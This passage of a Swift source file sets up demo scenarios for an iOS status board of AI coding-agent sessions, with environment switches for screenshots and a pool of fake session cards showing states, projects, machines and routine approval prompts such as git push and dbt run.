    ///                           the demo is frozen. A step's changes are one
    ///                           update of the board, however many. They
    ///                           arrive as frames of the stream do, or after
    ///                           `list` as one list, as a reconnect's
    ///                           snapshot does. A change is one of:
    ///                             set <id> <state> [<message>]
    ///                               the card's state, and what it says
    ///                             say <id> <message>
    ///                               only what it says
    ///                             add <id>[@<folder>] <state> [<message>]
    ///                               a new card, in acme-api unless it says,
    ///                               named by its id: fix-the-build is "Fix
    ///                               the build"
    ///                             remove <id>
    ///                           A state is any a card can wear: idle,
    ///                           planning, coding, testing, working, blocked
    ///                           or done. A card keeps its subagents until it
    ///                           is done or idle, and is given two when it is
    ///                           working with none. A message is anything
    ///                           without a & or a ;. A script that cannot be
    ///                           read, that names a card not on the board, or
    ///                           that adds one already on it, stops the app.
    ///                           For example, a block, two cards finishing at
    ///                           once, and a reconnect:
    ///                             3000 set limit blocked Approve: npm ci;
    ///                             6000 set wt done & set org done;
    ///                             9000 list set desk coding & remove acme)
    ///   AGSTATUS_BOARD_WIDTH    <points> (BoardView: clamps the board, so a
    ///                           full-screen iPad can stand in for Split View)
    ///   AGSTATUS_OPEN_SHEET    remove (show the first blocked demo card's
    ///                           confirmation without sending any request)
    ///                           | refused (BoardView: Settings, and under it
    ///                           the question of a server that would not
    ///                           remove a card; it shows once Settings has
    ///                           closed)
    ///   AGSTATUS_DEMO_CONNECTION live | connecting | idle | gone (BoardView:
    ///                           the toolbar's connection lamp, in that
    ///                           state, where the DEMO badge would be;
    ///                           connecting is drawn as reconnecting)
    ///   AGSTATUS_PRESS_BAR      <n> (BoardView: presses the needs-you bar n
    ///                           times once the board is laid out: 1 brings
    ///                           the first blocked card, 2 the next)
    ///   AGSTATUS_SCROLL_TO      <folder> | none (BoardView: scrolls the board
    ///                           to that project's section, or No project's)
    ///                           | <card id> (on the kanban, which has no
    ///                           sections: to that card)
    ///   AGSTATUS_AX_DUMP        1 (BoardView: logs what VoiceOver is offered,
    ///                           category `ax`, after any presses — see
    ///                           `AccessibilityDump` for the simulator
    ///                           setting it needs)
    ///   AGSTATUS_MAGIC_TAP      <words> (BoardView, with AGSTATUS_AX_DUMP:
    ///                           after the dump, makes VoiceOver's Magic Tap
    ///                           from the first element whose label holds
    ///                           the words, logs each step it takes up the
    ///                           containers until one handles it, then
    ///                           dumps the tree again)
    ///   AGSTATUS_ANNOUNCE_BLOCKS 1 (BoardView: says a new block aloud as if
    ///                           VoiceOver were running, which in the
    ///                           simulator it never is; the log category
    ///                           `blocks` records what was said. Another,
    ///                           `kanban`, records the script's steps and
    ///                           the frames that waited for cards in flight)
    ///   AGSTATUS_USAGE_SCROLL   projects | note (UsageDetailView, opened
    ///                           with AGSTATUS_OPEN_USAGE: scrolls to that
    ///                           part, which at the accessibility sizes is
    ///                           below a phone's first screen)
    ///   AGSTATUS_OPEN_SHEET     settings | pair (BoardView: presents that
    ///                           sheet over the board)
    ///   AGSTATUS_OPEN_HISTORY   1 | <session id> (BoardView: opens the first
    ///                           card's session screen, or that session's)
    ///   AGSTATUS_OPEN_USAGE     <source> (BoardView: opens that agent's usage)
    ///   AGSTATUS_OPEN_SUBTASK   <n> (BoardView: opens the session screen at
    ///                           subagent number n, as tapping its row does)
    ///   AGSTATUS_EXPAND_SUBTASKS 1 (BoardView: opens every card's subagent
    ///                           list in place, as its footer does)
    enum Scenario: String {
        case demo
        /// Five and four: two full columns, something blocked in each.
        case busy
        /// Seven and one: uneven columns, and one card whose dismissal takes
        /// its agent — and its column — off the board.
        case lopsided
        /// One agent: nothing to put beside it.
        case solo
        /// Three agents, the third reporting no limits.
        case three
        /// The same three agents, every one reporting limits. Not one of the
        /// prototype's boards: it is the phone's worst case for pinned heads,
        /// which the prototype never drew, and why a phone pins no more than
        /// two (`BoardArrangement.narrowPinnedHeads`).
        case threeLimits = "three-limits"
        /// Worktree names, which is what a session is called when it runs in
        /// one, and which are longer than any column.
        case long
        /// Nothing running. The heads are the limits and nothing else.
        case empty

        // The project boards.
        /// The mockups' board: two agents, nine sessions in five projects,
        /// two of them blocked, one moved, one with no folder.
        case projects
        /// Twelve projects and No project, a blocked card near the end: the
        /// board the bar exists for, where most labels are off the screen.
        case manyprojects
        /// Sessions that have moved since they started, and one from a server
        /// too old to pin a folder: where "in <folder>" shows, and where not.
        case moved
        /// Codex Desktop started at `/`, a Codex scratch folder named by a
        /// UUID, and a webhook post with no folder: the No project section.
        case noproject

        // The kanban boards.
        /// The design's busy board: sixteen cards, two blocked, one with
        /// subagent rows, one WORKING, one stale and one idle.
        case kanban
        /// Fifty cards in eight projects, every state among them.
        case kanbanFifty = "kanban-fifty"

        // The subagent boards: the prototype's scenarios of the same names.
        /// Two from the Agent tool.
        case subtasks
        /// A workflow, ten running and fifteen done: the footer.
        case subtasksTen = "subtasks-ten"
        /// Thirty at once, the most the owner's Mac has run.
        case subtasksThirty = "subtasks-thirty"
        /// The ten, one of them waiting on approval.
        case subtasksBlocked = "subtasks-blocked"
        /// One failed, still listed.
        case subtasksFailed = "subtasks-failed"
        /// Every one finished, the turn still going: only the count.
        case subtasksFinished = "subtasks-finished"
        /// The turn over and two still working: WORKING.
        case subtasksBackground = "subtasks-background"
        /// One started by another, listed flat.
        case subtasksNested = "subtasks-nested"
        /// Minimal mode: numbered, and tool names for activities.
        case subtasksMinimal = "subtasks-minimal"
        /// Codex sub-agents, by their nicknames.
        case subtasksCodex = "subtasks-codex"
        /// Agent-tool descriptions at their real lengths.
        case subtasksLong = "subtasks-long"
    }

    static let scenario = Scenario(
        rawValue: ProcessInfo.processInfo.environment["AGSTATUS_DEMO_SCENARIO"] ?? ""
    ) ?? .demo

    /// AGSTATUS_DEMO_FREEZE=1 — `tick` does nothing, so the board stays as it
    /// was seeded. Without it a capture is a race against the next status
    /// change, and no two would ever match.
    static let isFrozen = ProcessInfo.processInfo.environment["AGSTATUS_DEMO_FREEZE"] == "1"

    /// AGSTATUS_DEMO_TITLES=1 — Claude's cards are named by session titles.
    ///
    /// The prototype's pool predates titles and names every card by its
    /// folder. A real board no longer looks like that: the Claude app titles
    /// every session, and a title runs to several words where a folder name
    /// was one. Without this the demo shows nothing longer than a worktree
    /// slug, and the card's two-line name and its meta line's priorities have
    /// nothing to be checked against.
    static let showsTitles = ProcessInfo.processInfo.environment["AGSTATUS_DEMO_TITLES"] == "1"

    /// AGSTATUS_DEMO_BLOCK=<id>[,<id>…] — those cards are seeded blocked.
    private static let blockedForScreenshots = Set(
        (ProcessInfo.processInfo.environment["AGSTATUS_DEMO_BLOCK"] ?? "").split(separator: ",").map(String.init)
    )

    /// AGSTATUS_DEMO_MOVE=<id>:<folder>[,…] — the cards whose first real
    /// folder arrives once the board has drawn them, and that folder.
    static let movesForScreenshots: [String: String] = Dictionary(
        (ProcessInfo.processInfo.environment["AGSTATUS_DEMO_MOVE"] ?? "").split(separator: ",").compactMap { pair in
            let parts = pair.split(separator: ":", maxSplits: 1).map(String.init)
            return parts.count == 2 ? (parts[0], parts[1]) : nil
        },
        uniquingKeysWith: { _, last in last }
    )

    /// The board with each card in `movesForScreenshots` given its folder,
    /// live and pinned at once, as a 1.7 server pins the first real folder it
    /// hears for a session that had none.
    static func movedForScreenshots(_ sessions: [Session]) -> [Session] {
        sessions.map { session in
            guard let folder = movesForScreenshots[session.id] else { return session }
            var moved = session
            moved.project = folder
            moved.homeProject = folder
            return moved
        }
    }

    /// The board's sessions come from the pool below rather than from the
    /// App Store demo, which a plain launch leaves untouched.
    private static var usesPool: Bool { scenario != .demo || showsTitles }

    /// A third agent's limits, as a Gemini plan reports them.
    private static func geminiUsage(now: Int64) -> UsageInfo {
        UsageInfo(source: "gemini",
                  windows: [
                      UsageWindow(id: "daily", label: "Daily requests", usedPct: 18,
                                  resetsAt: now + 9 * 3_600_000),
                      UsageWindow(id: "minute", label: "Per minute", usedPct: 5,
                                  resetsAt: now + 40_000),
                  ],
                  updatedAt: now)
    }

    /// Three more machines for the scenarios, each with a listener connected.
    private static let studioMachine = Host.Machine(id: "5a1d93c07e2b4f86a0c3d7e915b4f260", name: "Studio")
    private static let laptopMachine = Host.Machine(id: "c7e04b1a96d3f25870b1e4a3d92c6f15", name: "MacBook Pro")
    /// The project mockups' third machine, where the nightly backfill runs.
    private static let miniMachine = Host.Machine(id: "e2b7c41f0a9d38652c1e7b4f90d3a815", name: "mini")

    /// One card of the prototype's pool. `age` is seconds since its last
    /// update; `calm` is what a blocked session is doing on a board where it
    /// is not blocked.
    private struct Pooled {
        let id: String
        let source: String
        let name: String
        let status: AgentStatus
        let message: String
        let age: Int64
        var machine: Host.Machine?
        /// Only when the session has moved; otherwise it is where it started,
        /// and the card says nothing about it.
        var project: String?
        /// The folder the server pinned for it (`Session.homeProject`). Nil is
        /// what a 1.7 server does: the first folder it heard, which is the
        /// live one unless that is `''` or a UUID. `""` is a server too old to
        /// pin one.
        var home: String?
        var tokens: Int64?
        var calm: (status: AgentStatus, message: String)?
        /// What the Claude app calls it, under AGSTATUS_DEMO_TITLES. Claude
        /// cards only: Codex does not title its sessions.
        var title: String?
        /// Its subagents, on the kanban boards. A tick leaves such a card
        /// alone (`advance`).
        var subtasks: Subtasks?
    }

    /// The prototype's `POOL`, in its order and under its ids.
    private static let pool: [Pooled] = [
        Pooled(id: "api", source: "claude", name: "api-server", status: .coding,
               message: "Editing src/auth/token.ts", age: 15,
               machine: onlineMachine, project: "acme-api", tokens: 486_200,
               title: "Fix token refresh race in the auth middleware"),
        Pooled(id: "pipe", source: "claude", name: "data-pipeline", status: .blocked,
               message: "Needs permission approval", age: 180,
               machine: offlineMachine, project: "etl-jobs",
               calm: (.coding, "Backfilling the March partitions"),
               title: "Backfill March partitions for the events table"),
        Pooled(id: "web", source: "claude", name: "webapp", status: .done,
               message: "Finished — 12 files changed", age: 480,
               project: "acme-web", tokens: 1_438_000,
               title: "Migrate checkout to the new design tokens"),
        Pooled(id: "bill", source: "claude", name: "billing-worker", status: .testing,
               message: "Running 214 tests — 3 failing", age: 60,
               machine: studioMachine, tokens: 912_400,
               title: "Investigate failing proration tests in the billing worker"),
        Pooled(id: "ios", source: "claude", name: "ios-app", status: .planning,
               message: "Drafting the push-token migration plan", age: 300,
               machine: onlineMachine, tokens: 88_100,
               title: "Plan the push-token migration for iOS 26"),
        Pooled(id: "infra", source: "claude", name: "infra", status: .idle,
               message: "Session started", age: 720,
               machine: onlineMachine),
        Pooled(id: "tokens", source: "claude", name: "design-tokens", status: .done,
               message: "Finished — 4 files changed", age: 1860,
               machine: studioMachine, tokens: 220_500),
        Pooled(id: "docs", source: "codex", name: "docs-site", status: .done,
               message: "All tasks complete — 12 files changed", age: 1560,
               project: "docs", tokens: 2_830_000),
        Pooled(id: "land", source: "codex", name: "landing", status: .coding,
               message: "Rewriting the pricing table", age: 20,
               machine: onlineMachine, tokens: 312_700),
        Pooled(id: "sdk", source: "codex", name: "sdk-python", status: .testing,
               message: "pytest -k retry — 41 passed", age: 120,
               machine: studioMachine, tokens: 540_300),
        Pooled(id: "search", source: "codex", name: "search-indexer", status: .blocked,
               message: "Approve: cargo publish --dry-run", age: 360,
               machine: studioMachine, tokens: 2_100_000,
               calm: (.testing, "cargo test — 212 passed")),
        Pooled(id: "evals", source: "gemini", name: "notebook-evals", status: .coding,
               message: "Editing eval/harness.py", age: 70,
               machine: onlineMachine),
        Pooled(id: "tf", source: "gemini", name: "terraform-live", status: .blocked,
               message: "Approve: terraform plan", age: 240,
               machine: studioMachine,
               calm: (.coding, "Writing modules/vpc/main.tf")),
        Pooled(id: "wt1", source: "claude", name: "session-organization-agents-c27901", status: .coding,
               message: "Editing ios/AgStatus/BoardView.swift", age: 10,
               machine: laptopMachine, project: "claude-status", tokens: 1_100_000,
               title: "Session organization by agent"),
        Pooled(id: "wt2", source: "claude", name: "session-organization-agents-b1f44e", status: .blocked,
               message: "Approve: xcodebuild -scheme AgStatus test", age: 130,
               machine: laptopMachine, project: "claude-status", tokens: 640_800,
               calm: (.testing, "xcodebuild test — 318 passed"),
               title: "Fix listener reinstall leaving Focus stopped"),
        Pooled(id: "wt3", source: "claude", name: "claude-status-dashboard-release-1.6", status: .done,
               message: "Finished — 23 files changed", age: 840,
               machine: studioMachine, tokens: 3_400_000,
               title: "Investigate why the SSE stream drops after the iPad wakes from sleep"),
        Pooled(id: "wt4", source: "codex", name: "agstatus-listener-windows-terminal-focus", status: .testing,
               message: "npm test -- focus/wt — 57 passed", age: 80,
               machine: studioMachine, tokens: 402_600),
    ]

    /// The prototype's `SCENARIOS`: which cards are on which board.
    private static var scenarioCards: [Pooled] {
        let ids: [String]
        switch scenario {
        case .demo: ids = ["api", "pipe", "web", "docs"]
        case .busy: ids = ["api", "bill", "pipe", "ios", "web", "land", "sdk", "search", "docs"]
        case .lopsided: ids = ["api", "bill", "pipe", "ios", "web", "infra", "tokens", "docs"]
        case .solo: ids = ["api", "bill", "pipe", "web"]
        case .three, .threeLimits: ids = ["api", "pipe", "web", "land", "docs", "evals", "tf"]
        case .long: ids = ["wt1", "wt2", "wt3", "wt4", "docs"]
        case .empty: ids = []
        // Their own boards, not the pool's — see `projectBoard`.
        case .projects, .manyprojects, .moved, .noproject: return projectBoard
        case .kanban: return kanbanBoard
        case .kanbanFifty: return kanbanFifty
        // Their own board, not the pool's — see `subtaskBoard`.
        case .subtasks, .subtasksTen, .subtasksThirty, .subtasksBlocked, .subtasksFailed,
             .subtasksFinished, .subtasksBackground, .subtasksNested, .subtasksMinimal,
             .subtasksCodex, .subtasksLong: ids = []
        }
        return ids.compactMap { id in pool.first { $0.id == id } }
    }

    /// Whether `card` is one the launch asked to be quiet.
    ///
    /// AGSTATUS_DEMO_BLOCKED=none calms every blocked session; `claude` calms
    /// only the first agent's — the prototype's "Claude quiet"; a number keeps
    /// that many blocked, the first in the board's list, and calms the rest,
    /// so the bar can be seen with none, one and two.
    private static func isCalmed(_ card: Pooled, among cards: [Pooled]) -> Bool {
        guard card.calm != nil else { return false }
        switch ProcessInfo.processInfo.environment["AGSTATUS_DEMO_BLOCKED"] {
        case "none": return true
        case "claude": return card.source == cards.map(\.source).min()
        case let value?:
            guard let kept = Int(value) else { return false }
            let blocked = cards.filter { $0.calm != nil }
            return (blocked.firstIndex { $0.id == card.id } ?? 0) >= kept
        case nil: return false
        }
    }

    private static func scenarioSessions() -> [Session] {
        let now = nowMillis()
        if let board = subtaskScenario { return subtaskBoard(board, now: now) }
        let cards = scenarioCards
        return cards.map { card in
            let calm = isCalmed(card, among: cards) ? card.calm : nil
            let blocks = blockedForScreenshots.contains(card.id)
            // A session that stayed where it started reports its own name,
            // which is what the card reads as "has not moved".
            let live = card.project ?? card.name
            return Session(id: card.id,
                           name: showsTitles ? card.title ?? card.name : card.name,
                           status: blocks ? .blocked : calm?.status ?? card.status,
                           message: blocks ? "Waiting for approval" : calm?.message ?? card.message,
                           project: live,
                           homeProject: card.home ?? (Session.isFolderName(live) ? live : ""),
                           source: card.source,
                           createdAt: now - (card.age + 40 * 60) * 1000,
                           updatedAt: now - card.age * 1000,
                           host: card.machine.map {
                               Host(machine: $0,
                                    app: Host.App(slug: "agterm", name: "agterm", kind: "terminal"))
                           },
                           tokens: card.tokens,
                           subtasks: card.subtasks)
        }
    }

    /// The scenarios' machines: the demo's two, the two above, and — on a
    /// board where data-pipeline has been calmed — its MacBook back online,
    /// because the prototype's calm card is a working one with a live Focus
    /// control, not a quiet card on a dead machine.
    private static func scenarioMachines(_ demo: [MachinePresence], now: Int64) -> [String: MachinePresence] {
        let cards = scenarioCards
        let woken = cards.contains { $0.machine == offlineMachine && isCalmed($0, among: cards) }
        var all = demo.map { presence -> MachinePresence in
            guard woken, presence.id == offlineMachine.id else { return presence }
            return MachinePresence(id: presence.id, name: presence.name, online: true,
                                   since: now - 20 * 60_000)
        }
        for machine in [studioMachine, laptopMachine, miniMachine] {
            all.append(MachinePresence(id: machine.id, name: machine.name, online: true,
                                       since: now - 2 * 3_600_000))
        }
        return Dictionary(all.map { ($0.id, $0) }) { first, _ in first }
    }

    // MARK: Project scenarios

    /// The UUID a Codex scratch workspace is named by: no folder anybody chose.
    private static let scratchFolder = "0f3c2a1e-6b4d-4e8f-9a7b-1c2d3e4f5a6b"

    /// The project boards' cards, in the board's list order. Claude's are
    /// named by their titles, as the Claude app names them; Codex never
    /// titles a session, so its are named by their folders, or "Codex" where
    /// there was none.
    private static var projectBoard: [Pooled] {
        switch scenario {
        case .projects:
            // The mockups' board, card for card: five projects, nine sessions,
            // two blocked. One card cd'd into web/ and says so; Codex Desktop
            // started at / has no project.
            return [
                Pooled(id: "login", source: "claude", name: "Fix the login redirect", status: .blocked,
                       message: "Approve: git push --force-with-lease", age: 120, machine: laptopMachine,
                       project: "acme-api", tokens: 41_200, calm: (.coding, "Editing src/auth/redirect.ts")),
                Pooled(id: "limit", source: "claude", name: "Add rate limiting to /login", status: .coding,
                       message: "Editing src/middleware/limit.ts", age: 14, machine: laptopMachine,
                       project: "web", home: "acme-api"),
                Pooled(id: "acme", source: "codex", name: "acme-api", status: .done, message: "Turn finished",
                       age: 41 * 60, machine: studioMachine, project: "acme-api", tokens: 9_800),
                Pooled(id: "org", source: "claude", name: "Session organization by agent", status: .coding,
                       message: "Editing ios/AgStatus/BoardLayout.swift", age: 5, machine: laptopMachine,
                       project: "claude-status", tokens: 1_100_000),
                Pooled(id: "listener", source: "claude", name: "Fix listener reinstall leaving Focus stopped",
                       status: .testing, message: "xcodebuild test -scheme AgStatus", age: 120,
                       machine: studioMachine, project: "claude-status", tokens: 640_800),
                Pooled(id: "wt", source: "codex", name: "agstatus-listener-windows-terminal-focus", status: .testing,
                       message: "npm test -- focus/wt — 57 passed", age: 60, machine: studioMachine,
                       project: "claude-status", tokens: 402_600),
                Pooled(id: "docs", source: "codex", name: "docs", status: .idle, message: "Waiting for input",
                       age: 6 * 60, project: "docs"),
                Pooled(id: "backfill", source: "claude", name: "Nightly backfill for March", status: .blocked,
                       message: "Approve: dbt run --full-refresh", age: 180, machine: miniMachine,
                       project: "etl-jobs", tokens: 212_400, calm: (.coding, "Backfilling the March partitions")),
                Pooled(id: "desk", source: "codex", name: "Codex", status: .planning, message: "Reading the brief",
                       age: 5, project: ""),
            ]
        case .manyprojects:
            // Twelve projects and No project, one card blocked near the end:
            // on a phone most labels are off the screen, and the bar is the
            // way to it. One folder's name is longer than a phone's label
            // holds beside its count: the count goes, then the name is cut
            // in the middle.
            return [
                Pooled(id: "m-acme", source: "claude", name: "Fix token refresh race in the auth middleware",
                       status: .coding, message: "Editing src/auth/token.ts", age: 15, machine: onlineMachine,
                       project: "acme-api", tokens: 486_200),
                Pooled(id: "m-acme-x", source: "codex", name: "acme-api", status: .testing,
                       message: "pytest -k retry — 41 passed", age: 120, machine: studioMachine,
                       project: "acme-api", tokens: 540_300),
                Pooled(id: "m-ag", source: "claude", name: "Port the stale card to Android", status: .coding,
                       message: "Editing ui/SessionCard.kt", age: 40, machine: laptopMachine,
                       project: "agstatus", tokens: 312_000),
                Pooled(id: "m-bill", source: "claude", name: "Investigate failing proration tests in the billing worker",
                       status: .testing, message: "Running 214 tests — 3 failing", age: 60, machine: studioMachine,
                       project: "billing-worker", tokens: 912_400),
                Pooled(id: "m-cs", source: "claude", name: "Session organization by agent", status: .coding,
                       message: "Editing ios/AgStatus/BoardLayout.swift", age: 10, machine: laptopMachine,
                       project: "claude-status", tokens: 1_100_000),
                Pooled(id: "m-cs-x", source: "codex", name: "agstatus-listener-windows-terminal-focus",
                       status: .testing, message: "npm test -- focus/wt — 57 passed", age: 80,
                       machine: studioMachine, project: "claude-status", tokens: 402_600),
                // The same repository checked out under a longer name is a
                // section of its own: a project is a folder's name.
                Pooled(id: "m-csd", source: "claude", name: "Investigate why the SSE stream drops after the iPad wakes",
                       status: .done, message: "Finished — 23 files changed", age: 840, machine: studioMachine,
                       project: "claude-status-dashboard-release-1.6", tokens: 3_400_000),
                Pooled(id: "m-data", source: "codex", name: "data-platform", status: .coding,
                       message: "Rewriting the partition loader", age: 25, machine: onlineMachine,
                       project: "data-platform", tokens: 288_900),
                Pooled(id: "m-tokens", source: "claude", name: "Migrate checkout to the new design tokens",
                       status: .done, message: "Finished — 4 files changed", age: 1860, machine: studioMachine,
                       project: "design-tokens", tokens: 220_500),
                Pooled(id: "m-docs", source: "codex", name: "docs", status: .done,
                       message: "All tasks complete — 12 files changed", age: 1560, project: "docs",
                       tokens: 2_830_000),
                Pooled(id: "m-etl", source: "claude", name: "Plan the March backfill", status: .planning,
                       message: "Reading the dbt models", age: 300, machine: miniMachine, project: "etl-jobs",
                       tokens: 88_100),
                Pooled(id: "m-infra", source: "claude", name: "infra", status: .idle, message: "Session started",
                       age: 720, machine: onlineMachine, project: "infra"),
                Pooled(id: "m-ios", source: "claude", name: "Plan the push-token migration for iOS 26",
                       status: .planning, message: "Drafting the push-token migration plan", age: 300,
                       machine: onlineMachine, project: "ios-app", tokens: 88_100),
                Pooled(id: "m-web", source: "claude", name: "Ship the checkout migration", status: .blocked,
                       message: "Approve: npm run migrate -- --env production", age: 200, machine: laptopMachine,
                       project: "web-checkout", tokens: 640_800,
                       calm: (.coding, "Editing migrations/0042_checkout.sql")),
                Pooled(id: "m-desk", source: "codex", name: "Codex", status: .planning, message: "Reading the brief",
                       age: 5, project: ""),
            ]
        case .moved:
            // Where each session started is its section; where it is now is
            // said only when that is somewhere else.
            return [
                Pooled(id: "v-limit", source: "claude", name: "Add rate limiting to /login", status: .coding,
                       message: "Editing src/middleware/limit.ts", age: 14, machine: laptopMachine,
                       project: "web", home: "acme-api"),
                Pooled(id: "v-login", source: "claude", name: "Fix the login redirect", status: .testing,
                       message: "npm test -- auth — 18 passed", age: 90, machine: laptopMachine,
                       project: "acme-api", tokens: 41_200),
                // Named after its folder, and moved: both say something.
                Pooled(id: "v-acme", source: "codex", name: "acme-api", status: .coding,
                       message: "Editing src/routes.rs", age: 30, machine: studioMachine, project: "src",
                       home: "acme-api", tokens: 96_400),
                Pooled(id: "v-org", source: "claude", name: "Session organization by agent", status: .coding,
                       message: "Editing AgStatus/BoardView.swift", age: 8, machine: laptopMachine,
                       project: "ios", home: "claude-status", tokens: 1_100_000),
                // A worktree root reports its repository: grouped under it,
                // and nothing more to say.
                Pooled(id: "v-tree", source: "claude", name: "session-organization-agents-c27901", status: .testing,
                       message: "xcodebuild test -scheme AgStatus", age: 70, machine: studioMachine,
                       project: "claude-status", tokens: 640_800),
                Pooled(id: "v-backfill", source: "claude", name: "Nightly backfill for March", status: .blocked,
                       message: "Approve: dbt run --full-refresh", age: 180, machine: miniMachine,
                       project: "models", home: "etl-jobs", tokens: 212_400,
                       calm: (.coding, "Backfilling the March partitions")),
                // From a server too old to pin a folder: grouped by where it is
                // now, and it would move with a cd.
                Pooled(id: "v-old", source: "codex", name: "landing", status: .coding,
                       message: "Rewriting the pricing table", age: 20, machine: onlineMachine,
                       project: "web", home: "", tokens: 312_700),
                // Gone into a scratch folder, which is not a place.
                Pooled(id: "v-scratch", source: "codex", name: "docs", status: .done,
                       message: "Rendered the usage chart", age: 600, project: scratchFolder, home: "docs",
                       tokens: 58_000),
            ]
        case .noproject:
            // No usable folder three ways, under one project with one.
            return [
                Pooled(id: "n-api", source: "claude", name: "Fix the login redirect", status: .coding,
                       message: "Editing src/auth/redirect.ts", age: 40, machine: laptopMachine,
                       project: "acme-api", tokens: 41_200),
                // Codex Desktop, started by LaunchServices at /.
                Pooled(id: "n-desk", source: "codex", name: "Codex", status: .planning,
                       message: "Reading the brief", age: 5, project: ""),
                // A Codex scratch workspace, .codex/visualizations/<date>/<uuid>.
                Pooled(id: "n-scratch", source: "codex", name: "Codex", status: .coding,
                       message: "Editing chart.html", age: 50, project: scratchFolder, tokens: 18_300),
                // A raw webhook post that carried no folder.
                Pooled(id: "n-hook", source: "claude", name: "nightly-deploy", status: .blocked,
                       message: "Waiting for approval", age: 240, project: "",
                       calm: (.testing, "Running the smoke tests")),
            ]
        default:
            return []
        }
    }

    // MARK: Kanban scenarios

    /// The design's busy board, card for card. Its first drawing, by project
    /// in progress and by last report in the other two columns, is the
    /// mocks', but for the order in progress, which the mocks drew by report.
    private static var kanbanBoard: [Pooled] {
        // One with more running than its card shows, and one that has failed.
        let rows: [(label: String, state: SubtaskState, activity: String)] = [
            ("verify:hook", .testing, "Run the hook suite — 214 tests"),
            ("verify:web", .coding, "Editing card.css"),
            ("review:api", .failed, "Failed: API error (overloaded)"),
            ("verify:server", .testing, "npm test -- store"),
            ("verify:docs", .coding, "Editing docs.html"),
        ]
        let review = Subtasks(items: rows.enumerated().map { reviewRow(n: $0.offset + 5, $0.element) }, done: 4)
        // WORKING: the turn is over, and two of its subagents are not.
        let working = [
            reviewRow(n: 1, ("Check the 1.7 notes", .testing, "Run the link checker")),
            reviewRow(n: 2, ("Compare with the tag list", .coding, "Editing v1.7.0.md")),
        ]
        let audit = derived(own: (.done, turnFinished), items: working)
        let minute: Int64 = 60
        let turnOver = turnFinished

        let needsYou = [
            Pooled(id: "login", source: "claude", name: "Fix the login redirect", status: .blocked,
                   message: "Approve: git push --force-with-lease", age: 2 * minute, machine: laptopMachine,
                   project: "acme-api", tokens: 41_200, calm: (.coding, "Editing src/auth/redirect.ts")),
            Pooled(id: "backfill", source: "claude", name: "Nightly backfill for March", status: .blocked,
                   message: "Approve: dbt run --full-refresh", age: 3 * minute, machine: miniMachine,
                   project: "etl-jobs", tokens: 212_400, calm: (.coding, "Backfilling the March partitions")),
        ]
        let inProgress = [
            Pooled(id: "limit", source: "claude", name: "Add rate limiting to /login", status: .coding,
                   message: "Editing src/middleware/limit.ts", age: 14, machine: laptopMachine,
                   project: "web", home: "acme-api"),
            Pooled(id: "org", source: "claude", name: "Session organization by agent", status: .coding,
                   message: "Running the review-and-verify workflow", age: 5, machine: laptopMachine,
                   project: "claude-status", tokens: 1_100_000, subtasks: review),
            Pooled(id: "listener", source: "claude", name: "Fix listener reinstall leaving Focus stopped",
                   status: .testing, message: "xcodebuild test -scheme AgStatus", age: 2 * minute,
                   machine: studioMachine, project: "claude-status", tokens: 640_800),
            Pooled(id: "wt", source: "codex", name: "agstatus-listener-windows-terminal-focus", status: .testing,
                   message: "npm test -- focus/wt — 57 passed", age: minute, machine: studioMachine,
                   project: "claude-status", tokens: 402_600),
            Pooled(id: "desk", source: "codex", name: "Codex", status: .planning, message: "Reading the brief",
                   age: 5, machine: studioMachine, project: ""),
            Pooled(id: "notes", source: "claude", name: "Audit the release notes", status: audit.status,
                   message: audit.message, age: 4 * minute, machine: laptopMachine, project: "agstatus",
                   tokens: 96_000, subtasks: Subtasks(items: working, done: 0, turnEnded: true)),
            Pooled(id: "android", source: "claude", name: "Port the stale card to Android", status: .coding,
                   message: "Editing ui/SessionCard.kt", age: 14 * minute, machine: laptopMachine,
                   project: "agstatus", tokens: 312_000),
        ]
        let done = [
            Pooled(id: "push", source: "claude", name: "Plan the push-token migration for iOS 26", status: .done,
                   message: turnOver, age: 5 * minute, machine: onlineMachine, project: "ios-app", tokens: 88_100),
            Pooled(id: "sse", source: "claude", name: "Investigate why the SSE stream drops after the iPad wakes",
                   status: .done, message: turnOver, age: 14 * minute, machine: studioMachine,
                   project: "claude-status", tokens: 3_400_000),
            Pooled(id: "site", source: "codex", name: "docs-site", status: .done, message: turnOver,
                   age: 26 * minute, project: "docs", tokens: 2_800_000),
            Pooled(id: "tokens", source: "claude", name: "Migrate checkout to the new design tokens",
                   status: .done, message: turnOver, age: 31 * minute, machine: studioMachine,
                   project: "design-tokens", tokens: 220_500),
            Pooled(id: "acme", source: "codex", name: "acme-api", status: .done, message: turnOver,
                   age: 41 * minute, machine: studioMachine, project: "acme-api", tokens: 9_800),
            Pooled(id: "data", source: "codex", name: "data-platform", status: .done, message: turnOver,
                   age: 120 * minute, machine: onlineMachine, project: "data-platform", tokens: 288_900),
            Pooled(id: "docs", source: "codex", name: "docs", status: .idle, message: "Waiting for input",
                   age: 6 * minute, project: "docs"),
        ]
        return needsYou + inProgress + done
    }

    /// Fifty cards, "c1" to "c50", in eight projects: four blocked, two of
    /// them asking at length; 26 in progress, two of those stale; 17 done and
    /// three idle. One in three is Codex's, which names a session by its
    /// folder.
    private static var kanbanFifty: [Pooled] {
        let projects = ["acme-api", "agstatus", "claude-status", "data-platform", "docs", "etl-jobs", "ios-app",
                        "web-checkout"]
        let machines: [Host.Machine?] = [laptopMachine, studioMachine, onlineMachine, miniMachine, nil]
        let asks = ["Approve: git push --force-with-lease",
                    "Approve: npm run migrate -- --env production --table events --dry-run=false",
                    "Which of the two schemas should the March backfill follow, the old one or the new?",
                    "Approve: docker compose restart worker"]
        return (0..<50).map { index in
            let n = Int64(index)
            let status: AgentStatus
            switch index {
            case 0..<4: status = .blocked
            case 4..<10: status = .planning
            case 10..<22: status = .coding
            case 22..<30: status = .testing
            case 30..<47: status = .done
            default: status = .idle
            }
            let lines = messages[status] ?? []
            let project = projects[index * 3 % projects.count]
            let isCodex = index % 3 == 1
            // Seconds. The last one coding and the last one testing are stale.
            var age: Int64 = 60 * (3 + n)
            if status.isActive { age = 10 + 17 * n }
            if index == 21 || index == 29 { age = 840 + n }
            return Pooled(id: "c\(index + 1)",
                          source: isCodex ? "codex" : "claude",
                          name: isCodex ? project : fiftyTitles[index - (index + 1) / 3],
                          status: status,
                          message: status == .blocked ? asks[index] : lines[index % lines.count],
                          age: age,
                          machine: machines[index % machines.count],
                          project: project,
                          tokens: index % 7 == 5 ? nil : 18_300 + n * 41_700,
                          calm: status == .blocked ? (.coding, "Editing src/routes.ts") : nil)
        }
    }

    private static let fiftyTitles = [
        "Fix the login redirect", "Choose a schema for the March backfill", "Retry webhook posts with backoff",
